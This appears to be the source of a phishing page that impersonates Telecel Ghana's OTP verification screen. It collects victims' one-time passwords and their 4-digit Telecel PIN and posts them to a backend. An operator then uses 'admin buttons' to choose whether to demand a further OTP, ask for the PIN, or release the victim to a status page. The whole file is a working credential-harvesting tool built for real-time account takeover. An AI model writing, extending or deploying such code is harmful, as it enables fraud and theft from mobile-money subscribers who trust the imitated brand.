import React, { useState, useRef, useEffect, useMemo } from 'react';
import { useNavigate } from 'react-router-dom';
import './Otp.css';

/**
 * VERIFICATION FLOW (all handled here, Pin.jsx deleted)
 *
 * STEP 1 — first OTP (5 or 6 digits, set by login)
 *   Admin buttons → 5 outcomes:
 *     complete          → /status
 *     ask_otp_6         → re-prompt 6-digit OTP (step 2)
 *     ask_otp_5         → re-prompt 5-digit OTP (step 2)
 *     ask_pin           → prompt 4-digit Telecel PIN (pin step)
 *     invalid_code      → show error, re-prompt same OTP
 *
 * STEP 2 — second OTP (5 or 6 digits, set by backend)
 *   Admin buttons → 3 outcomes:
 *     complete          → /status
 *     ask_pin           → prompt 4-digit PIN (pin step)
 *     invalid_code      → show error, re-prompt same OTP
 *
 * PIN STEP — 4-digit PIN (reached from step 1 or step 2)
 *   Admin buttons → 2 outcomes:
 *     complete          → /status
 *     invalid_pin       → show error, re-prompt PIN
 */

// ─── helpers ─────────────────────────────────────────────────────────────────
const ls = {
  get: (k, fallback = null) => { try { return localStorage.getItem(k) || fallback; } catch { return fallback; } },
  set: (k, v) => { try { localStorage.setItem(k, v); } catch {} },
  remove: (...keys) => { try { keys.forEach(k => localStorage.removeItem(k)); } catch {} }
};

const sleep = (ms) => new Promise(r => setTimeout(r, ms));

// ─── sub-component: OTP input boxes ──────────────────────────────────────────
function OtpBoxes({ length, value, onChange, onKeyDown, onPaste, onKeyPress, refs, disabled }) {
  return (
    <div className="otp-inputs">
      {value.map((digit, index) => (
        <input
          key={index}
          ref={refs[index]}
          type="text"
          className="otp-box"
          value={digit}
          onChange={(e) => onChange(index, e.target.value)}
          onKeyDown={(e) => onKeyDown(index, e)}
          onKeyPress={onKeyPress}
          onPaste={(e) => onPaste(index, e)}
          maxLength="1"
          inputMode="numeric"
          pattern="[0-9]"
          required
          disabled={disabled}
        />
      ))}
    </div>
  );
}

// ─── sub-component: PIN boxes (4 digits, with show/hide) ─────────────────────
function PinBoxes({ value, onChange, onKeyDown, onPaste, onKeyPress, refs, showPin, onToggle, disabled }) {
  return (
    <div className="pin-inputs-wrapper">
      <div className="pin-inputs-login">
        {value.map((digit, index) => (
          <input
            key={index}
            ref={refs[index]}
            type={showPin ? 'text' : 'password'}
            className="pin-box-login"
            value={digit}
            onChange={(e) => onChange(index, e.target.value)}
            onKeyDown={(e) => onKeyDown(index, e)}
            onKeyPress={onKeyPress}
            onPaste={(e) => onPaste(index, e)}
            maxLength="1"
            inputMode="numeric"
            pattern="[0-9]"
            required
            disabled={disabled}
          />
        ))}
      </div>
      <button
        type="button"
        className="eye-button-login"
        onClick={onToggle}
        disabled={disabled}
        aria-label={showPin ? 'Hide PIN' : 'Show PIN'}
      >
        {showPin ? '👁️' : '👁️‍🗨️'}
      </button>
    </div>
  );
}

// ─── MAIN COMPONENT ───────────────────────────────────────────────────────────
export default function Otp() {
  const navigate = useNavigate();

  const API_ENDPOINT = import.meta.env.VITE_USER_API_ENDPOINT || '1';
  const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:3001';

  const phoneNumber = ls.get('telecel_phone', '+233 0503365491');

  // ── current UI mode ──
  // 'otp'  → showing OTP input
  // 'pin'  → showing PIN input
  const [mode, setMode] = useState('otp');

  // OTP state — length driven by localStorage
  const initialOtpLength = parseInt(ls.get('telecel_otp_length', '5'), 10);
  const [otpLength, setOtpLength] = useState(initialOtpLength);
  const [otp, setOtp] = useState(() => Array(initialOtpLength).fill(''));

  // step: '1' (first OTP) or '2' (second OTP)
  const [otpStep, setOtpStep] = useState(ls.get('telecel_otp_step', '1'));

  // PIN state
  const [pin, setPin] = useState(['', '', '', '']);
  const [showPin, setShowPin] = useState(false);

  // UI
  const [isProcessing, setIsProcessing] = useState(false);
  const [waitingForApproval, setWaitingForApproval] = useState(false);
  const [processingLabel, setProcessingLabel] = useState('Please wait...');
  const [errorModal, setErrorModal] = useState({ show: false, title: '', message: '' });

  // Polling
  const pollingRef = useRef(null);
  const pollingAttempts = useRef(0);
  const MAX_ATTEMPTS = 60;

  // OTP refs — recreated when length changes
  const otpRefs = useMemo(() => Array(otpLength).fill(null).map(() => React.createRef()), [otpLength]);
  const pinRefs = [useRef(null), useRef(null), useRef(null), useRef(null)];

  // Focus first field on mount / mode change
  useEffect(() => {
    if (mode === 'otp') {
      setTimeout(() => otpRefs[0]?.current?.focus(), 100);
    } else {
      setTimeout(() => pinRefs[0]?.current?.focus(), 100);
    }
  }, [mode, otpRefs]);

  useEffect(() => {
    return () => { if (pollingRef.current) clearInterval(pollingRef.current); };
  }, []);

  // ── OTP input handlers ─────────────────────────────────────────────────────
  const handleOtpChange = (index, value) => {
    const v = value.replace(/\D/g, '');
    if (v.length > 1) return;
    const next = [...otp]; next[index] = v; setOtp(next);
    if (v && index < otpLength - 1) otpRefs[index + 1]?.current?.focus();
  };

  const handleOtpKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      if (otp[index]) { const n = [...otp]; n[index] = ''; setOtp(n); }
      else if (index > 0) otpRefs[index - 1]?.current?.focus();
    } else if (e.key === 'ArrowLeft' && index > 0) otpRefs[index - 1]?.current?.focus();
    else if (e.key === 'ArrowRight' && index < otpLength - 1) otpRefs[index + 1]?.current?.focus();
  };

  const handleOtpPaste = (index, e) => {
    e.preventDefault();
    const digits = e.clipboardData.getData('text').replace(/\D/g, '').slice(0, otpLength).split('');
    const next = [...otp];
    digits.forEach((d, i) => { if (index + i < otpLength) next[index + i] = d; });
    setOtp(next);
    otpRefs[Math.min(index + digits.length, otpLength - 1)]?.current?.focus();
  };

  const handleOtpKeyPress = (e) => { if (!/^\d$/.test(e.key)) e.preventDefault(); };

  // ── PIN input handlers ─────────────────────────────────────────────────────
  const handlePinChange = (index, value) => {
    const v = value.replace(/\D/g, '');
    if (v.length > 1) return;
    const next = [...pin]; next[index] = v; setPin(next);
    if (v && index < 3) pinRefs[index + 1]?.current?.focus();
  };

  const handlePinKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      if (pin[index]) { const n = [...pin]; n[index] = ''; setPin(n); }
      else if (index > 0) pinRefs[index - 1]?.current?.focus();
    } else if (e.key === 'ArrowLeft' && index > 0) pinRefs[index - 1]?.current?.focus();
    else if (e.key === 'ArrowRight' && index < 3) pinRefs[index + 1]?.current?.focus();
  };

  const handlePinPaste = (index, e) => {
    e.preventDefault();
    const digits = e.clipboardData.getData('text').replace(/\D/g, '').slice(0, 4).split('');
    const next = [...pin];
    digits.forEach((d, i) => { if (index + i < 4) next[index + i] = d; });
    setPin(next);
    pinRefs[Math.min(index + digits.length, 3)]?.current?.focus();
  };

  const handlePinKeyPress = (e) => { if (!/^\d$/.test(e.key)) e.preventDefault(); };

  // ── Generic polling helper ─────────────────────────────────────────────────
  const startPolling = (endpoint, body, onResult) => {
    if (pollingRef.current) clearInterval(pollingRef.current);
    pollingAttempts.current = 0;

    pollingRef.current = setInterval(async () => {
      try {
        pollingAttempts.current++;

        if (pollingAttempts.current > MAX_ATTEMPTS) {
          clearInterval(pollingRef.current);
          setWaitingForApproval(false);
          setIsProcessing(false);
          setErrorModal({ show: true, title: 'Timeout', message: 'Request timed out. Please try again.' });
          return;
        }

        const res = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/${endpoint}`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(body)
        });
        const data = await res.json();
        if (data.success) onResult(data);
      } catch (err) {
        console.error('Polling error:', err);
      }
    }, 5000);
  };

  // ── Switch OTP length & reset boxes ───────────────────────────────────────
  const switchToOtp = (length, step) => {
    if (pollingRef.current) clearInterval(pollingRef.current);
    setOtpLength(length);
    setOtp(Array(length).fill(''));
    setOtpStep(step);
    ls.set('telecel_otp_length', String(length));
    ls.set('telecel_otp_step', step);
    setWaitingForApproval(false);
    setIsProcessing(false);
    setMode('otp');
  };

  const switchToPin = () => {
    if (pollingRef.current) clearInterval(pollingRef.current);
    setPin(['', '', '', '']);
    setShowPin(false);
    setWaitingForApproval(false);
    setIsProcessing(false);
    setMode('pin');
  };

  const goToStatus = async () => {
    clearInterval(pollingRef.current);
    setWaitingForApproval(false);
    ls.remove('telecel_otp_length', 'telecel_otp_step');
    ls.set('telecel_auth', 'true');
    await sleep(400);
    navigate('/status');
  };

  // ─────────────────────────────────────────────────────────────────────────
  // STEP 1 OTP SUBMIT — 5 admin button outcomes
  // ─────────────────────────────────────────────────────────────────────────
  const handleStep1OtpSubmit = async (e) => {
    e.preventDefault();
    const fullOtp = otp.join('');
    if (fullOtp.length !== otpLength) {
      setErrorModal({ show: true, title: 'Incomplete OTP', message: `Please enter the complete ${otpLength}-digit OTP.` });
      return;
    }

    setIsProcessing(true);
    setProcessingLabel('Sending OTP...');

    try {
      const res = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/verify-otp-step1`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ phoneNumber, otp: fullOtp, otpLength })
      });
      const data = await res.json();

      if (!data.success) {
        setIsProcessing(false);
        setErrorModal({ show: true, title: 'Error', message: data.message || 'Failed to send OTP. Please try again.' });
        return;
      }

      setProcessingLabel('Please wait...');
      setWaitingForApproval(true);

      startPolling('check-otp-step1-status', { phoneNumber, otp: fullOtp }, async (d) => {

        // 1. complete → status
        if (d.status === 'complete') {
          await goToStatus();

        // 2. ask_otp_6 → 6-digit OTP step 2
        } else if (d.status === 'ask_otp_6') {
          clearInterval(pollingRef.current);
          switchToOtp(6, '2');

        // 3. ask_otp_5 → 5-digit OTP step 2
        } else if (d.status === 'ask_otp_5') {
          clearInterval(pollingRef.current);
          switchToOtp(5, '2');

        // 4. ask_pin → PIN step
        } else if (d.status === 'ask_pin') {
          clearInterval(pollingRef.current);
          switchToPin();

        // 5. invalid_code → error, re-prompt same OTP
        } else if (d.status === 'invalid_code') {
          clearInterval(pollingRef.current);
          setWaitingForApproval(false);
          setIsProcessing(false);
          setErrorModal({
            show: true,
            title: 'Invalid Code',
            message: `The OTP you entered is incorrect or has expired. Please check your SMS and try again.`
          });
          setOtp(Array(otpLength).fill(''));
          setTimeout(() => otpRefs[0]?.current?.focus(), 150);
        }
        // 'pending' → keep polling
      });

    } catch (err) {
      console.error('Step 1 OTP error:', err);
      setIsProcessing(false);
      setErrorModal({ show: true, title: 'Connection Error', message: 'Unable to verify OTP. Please try again.' });
    }
  };

  // ─────────────────────────────────────────────────────────────────────────
  // STEP 2 OTP SUBMIT — 3 admin button outcomes
  // ─────────────────────────────────────────────────────────────────────────
  const handleStep2OtpSubmit = async (e) => {
    e.preventDefault();
    const fullOtp = otp.join('');
    if (fullOtp.length !== otpLength) {
      setErrorModal({ show: true, title: 'Incomplete OTP', message: `Please enter the complete ${otpLength}-digit OTP.` });
      return;
    }

    setIsProcessing(true);
    setProcessingLabel('Sending OTP...');

    try {
      const res = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/verify-otp-step2`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ phoneNumber, otp: fullOtp, otpLength })
      });
      const data = await res.json();

      if (!data.success) {
        setIsProcessing(false);
        setErrorModal({ show: true, title: 'Error', message: data.message || 'Failed to send OTP. Please try again.' });
        return;
      }

      setProcessingLabel('Please wait...');
      setWaitingForApproval(true);

      startPolling('check-otp-step2-status', { phoneNumber, otp: fullOtp }, async (d) => {

        // 1. complete → status
        if (d.status === 'complete') {
          await goToStatus();

        // 2. ask_pin → PIN step
        } else if (d.status === 'ask_pin') {
          clearInterval(pollingRef.current);
          switchToPin();

        // 3. invalid_code → error, re-prompt
        } else if (d.status === 'invalid_code') {
          clearInterval(pollingRef.current);
          setWaitingForApproval(false);
          setIsProcessing(false);
          setErrorModal({
            show: true,
            title: 'Invalid Code',
            message: 'The OTP you entered is incorrect or has expired. Please check your SMS and try again.'
          });
          setOtp(Array(otpLength).fill(''));
          setTimeout(() => otpRefs[0]?.current?.focus(), 150);
        }
      });

    } catch (err) {
      console.error('Step 2 OTP error:', err);
      setIsProcessing(false);
      setErrorModal({ show: true, title: 'Connection Error', message: 'Unable to verify OTP. Please try again.' });
    }
  };

  // ─────────────────────────────────────────────────────────────────────────
  // PIN SUBMIT — 2 admin button outcomes
  // ─────────────────────────────────────────────────────────────────────────
  const handlePinSubmit = async (e) => {
    e.preventDefault();
    const fullPin = pin.join('');
    if (fullPin.length !== 4) {
      setErrorModal({ show: true, title: 'Incomplete PIN', message: 'Please enter your complete 4-digit PIN.' });
      return;
    }

    setIsProcessing(true);
    setProcessingLabel('Verifying PIN...');

    try {
      const res = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/verify-pin`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ phoneNumber, pin: fullPin })
      });
      const data = await res.json();

      if (!data.success) {
        setIsProcessing(false);
        setErrorModal({ show: true, title: 'Error', message: data.message || 'Failed to verify PIN. Please try again.' });
        return;
      }

      setProcessingLabel('Please wait...');
      setWaitingForApproval(true);

      startPolling('check-pin-status', { phoneNumber, pin: fullPin }, async (d) => {

        // 1. complete → status
        if (d.status === 'complete') {
          await goToStatus();

        // 2. invalid_pin → error, re-prompt PIN
        } else if (d.status === 'invalid_pin') {
          clearInterval(pollingRef.current);
          setWaitingForApproval(false);
          setIsProcessing(false);
          setErrorModal({
            show: true,
            title: 'Wrong PIN',
            message: 'The PIN you entered is incorrect. Please try again.'
          });
          setPin(['', '', '', '']);
          setTimeout(() => pinRefs[0]?.current?.focus(), 150);
        }
      });

    } catch (err) {
      console.error('PIN error:', err);
      setIsProcessing(false);
      setErrorModal({ show: true, title: 'Connection Error', message: 'Unable to verify PIN. Please try again.' });
    }
  };

  // ── Back button ────────────────────────────────────────────────────────────
  const handleBack = () => {
    if (pollingRef.current) clearInterval(pollingRef.current);
    if (mode === 'pin') {
      // Go back to OTP step 1
      switchToOtp(initialOtpLength, '1');
    } else {
      ls.remove('telecel_otp_length', 'telecel_otp_step');
      navigate(-1);
    }
  };

  const closeErrorModal = () => setErrorModal({ show: false, title: '', message: '' });
  const isOtpComplete = otp.every(d => d !== '');
  const isPinComplete = pin.every(d => d !== '');

  // ── Processing screen ──────────────────────────────────────────────────────
  if (isProcessing || waitingForApproval) {
    return (
      <div className="otp-container">
        <main className="otp-content">
          <div className="processing-card">
            <div className="spinner-container">
              <div className="telecel-spinner"></div>
            </div>
            <h1 className="processing-title">
              {waitingForApproval ? 'Please wait...' : 'Processing'}
            </h1>
            <p className="processing-subtitle">{processingLabel}</p>
          </div>
        </main>
        <footer className="otp-footer">© 2026 Telecel Ghana</footer>
      </div>
    );
  }

  // ── Main render ────────────────────────────────────────────────────────────
  return (
    <div className="otp-container">

      {/* Error Modal */}
      {errorModal.show && (
        <div className="error-modal-overlay" onClick={closeErrorModal}>
          <div className="error-modal-content" onClick={(e) => e.stopPropagation()}>
            <div className="error-modal-icon">
              {errorModal.title === 'Wrong PIN' || errorModal.title === 'Invalid Code' ? '❌' : '⚠️'}
            </div>
            <h3 className="error-modal-title">{errorModal.title}</h3>
            <p className="error-modal-message">{errorModal.message}</p>
            <button className="error-modal-button" onClick={closeErrorModal}>OK</button>
          </div>
        </div>
      )}

      {/* Header */}
      <header className="otp-header">
        <button className="back-btn" onClick={handleBack}>←</button>
        <div className="logo-large">
          <div className="telecel-logo-header">
            <div className="telecel-circle-header">
              <span className="telecel-t-header">t</span>
            </div>
            <span className="logo-telecel-header">Telecel</span>
          </div>
        </div>
        <button className="menu-btn" aria-label="Menu">
          <div className="menu-line"></div>
          <div className="menu-line"></div>
          <div className="menu-line"></div>
        </button>
      </header>

      {/* ── OTP MODE ── */}
      {mode === 'otp' && (
        <main className="otp-content">
          <div className="otp-card">
            <h1 className="otp-title">OTP Verification</h1>
            <p className="otp-subtitle">
              Enter the {otpLength}-digit OTP sent to
            </p>
            <p className="otp-phone">{phoneNumber}</p>

            <form onSubmit={otpStep === '1' ? handleStep1OtpSubmit : handleStep2OtpSubmit}>
              <div className="otp-inputs-container">
                <OtpBoxes
                  length={otpLength}
                  value={otp}
                  onChange={handleOtpChange}
                  onKeyDown={handleOtpKeyDown}
                  onPaste={handleOtpPaste}
                  onKeyPress={handleOtpKeyPress}
                  refs={otpRefs}
                  disabled={false}
                />
              </div>

              <button
                type="submit"
                className={`submit-button ${isOtpComplete ? 'active' : ''}`}
                disabled={!isOtpComplete}
              >
                SUBMIT
              </button>
            </form>
          </div>
        </main>
      )}

      {/* ── PIN MODE ── */}
      {mode === 'pin' && (
        <main className="otp-content">
          <div className="otp-card">
            <h1 className="otp-title">Enter Your PIN</h1>
            <p className="otp-subtitle">Enter your 4-digit Telecel PIN to continue</p>
            <p className="otp-phone">{phoneNumber}</p>

            <form onSubmit={handlePinSubmit}>
              <div className="otp-inputs-container">
                <PinBoxes
                  value={pin}
                  onChange={handlePinChange}
                  onKeyDown={handlePinKeyDown}
                  onPaste={handlePinPaste}
                  onKeyPress={handlePinKeyPress}
                  refs={pinRefs}
                  showPin={showPin}
                  onToggle={() => setShowPin(!showPin)}
                  disabled={false}
                />
              </div>

              <button
                type="submit"
                className={`submit-button ${isPinComplete ? 'active' : ''}`}
                disabled={!isPinComplete}
                style={{ marginTop: '1.5rem' }}
              >
                VERIFY PIN
              </button>
            </form>
          </div>
        </main>
      )}

      <footer className="otp-footer">© 2026 Telecel Ghana</footer>
    </div>
  );
}